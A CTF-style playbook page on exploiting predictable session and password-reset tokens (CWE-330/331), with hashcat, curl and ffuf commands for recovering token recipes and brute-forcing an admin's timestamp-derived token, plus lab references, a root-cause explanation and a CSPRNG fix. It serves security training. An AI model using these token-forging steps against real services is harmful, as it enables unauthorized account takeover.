# Predictable session / reset tokens (CWE-330, CWE-331)

**Signs**: token is a hash-looking hex string (32 = MD5, 40 = SHA-1, 64 = SHA-256) or short number;
two logins in the same second give the same token; a "refresh"/"rotate"/"re-auth" button makes a
privileged account log in *now*. Hint "minted from a clock", "a second's width".

## 1. Guess the recipe
Log in a few times and try candidate inputs offline:
```bash
python scripts/auth/token_recipe.py <observed_token> --user agent --ts-window 30
```
It tries md5/sha1/sha256 of combos like `user`, `user:ts`, `ts`, `user+ts`, `reset:user`,
`user:ts_ms`… around the current time and reports which reproduces your token.

Common bad recipes: `hash(username)`, `hash(username + timestamp)`, `hash("reset:" + username)[:20]`,
`uuid1()` (time-based), `random.seed(time)`, incrementing ints, `base64(user:time)`.

**With standard tools**: test a recipe by hand, or let hashcat find the timestamp.
```bash
echo -n 'agent' | sha1sum;  echo -n "agent:$(date +%s)" | sha1sum      # does one match your token?
echo '<observed_token>' > tok.txt
hashcat -m 100  -a 3 tok.txt 'agent:?d?d?d?d?d?d?d?d?d?d'      # sha1("agent:<10-digit unix ts>")
hashcat -m 0    -a 3 tok.txt 'agent?d?d?d?d?d?d?d?d?d?d'       # md5("agent<ts>")
hashcat -m 1400 -a 3 tok.txt 'reset:agent'                     # sha256 of a fixed string (no ?d)
```
Modes by length: 32 hex = `-m 0` (MD5), 40 = `-m 100` (SHA-1), 64 = `-m 1400` (SHA-256).
A hit shows you the exact recipe. **CyberChef** does the same by hand (MD5/SHA1/SHA2 operations).
A token cut short (`[:20]`) can't go into hashcat: hash the candidate and compare the first chars.

## 2. Predict the victim's token
```bash
# trigger the admin login (bot/refresh endpoint) and record your clock around it
python scripts/auth/ts_token_brute.py $T --trigger /bot/refresh-oncall \
      --check /ticket/admin --cookie-name token --fmt 'sha1:admin:{ts}' --window 5
```
`--fmt` = `algo:template` with `{ts}` (unix seconds), `{ms}` (milliseconds) or `{user}`.
Clock skew? widen `--window`. Token as header/param? `--header` / `--param`.

**With standard tools** (curl + bash + ffuf):
```bash
now=$(date +%s); curl -s $T/bot/refresh-oncall >/dev/null            # trigger the admin login
for ts in $(seq $((now-5)) $((now+5))); do echo -n "admin:$ts" | sha1sum | cut -d' ' -f1; done > cands.txt
ffuf -u $T/ticket/admin -b 'token=FUZZ' -w cands.txt -mc 200          # the 200 line is the admin token
```
Header instead of cookie: `-H 'Authorization: Bearer FUZZ'`. Burp Intruder with `cands.txt` works too.

## 3. Randomness check
Collect 50+ tokens (Burp Sequencer) — low entropy, sequential bytes or repeated prefixes ⇒ brute
the small space.

Seen in: `auth9` (`sha1("admin:<unix_ts>")` minted by `/bot/refresh-oncall`, checked on
`/ticket/admin` via `token` cookie), `auth11` (reset token `sha256("reset:"+user)[:20]` →
[password-reset](password-reset.md)).

## Why it happens
Session/reset tokens are made from guessable inputs (username, a timestamp, a counter) with a hash,
or with `random` instead of a cryptographic RNG. Hashing doesn't add secrecy: if you know the inputs
you can compute the same hash. A timestamp only has a few possible values per minute.
```python
token = sha1(f"{user}:{int(time.time())}".encode()).hexdigest()   # user known + ~60 values/min
sid = str(random.randint(0, 10**6))                               # Mersenne Twister, guessable
```

## Fix
- `secrets.token_urlsafe(32)` / `os.urandom` (≥128 bits from a CSPRNG); never derive tokens from
  user data or time.
- Expire and rotate tokens; bind them server-side to the session.

**Explain it (exam)**: "Use of insufficiently random values (CWE-330/331): the token is
`sha1("admin:<unix time>")`; after triggering a login we brute-force the few seconds of possible
timestamps and get the admin's token. Fix: CSPRNG tokens."
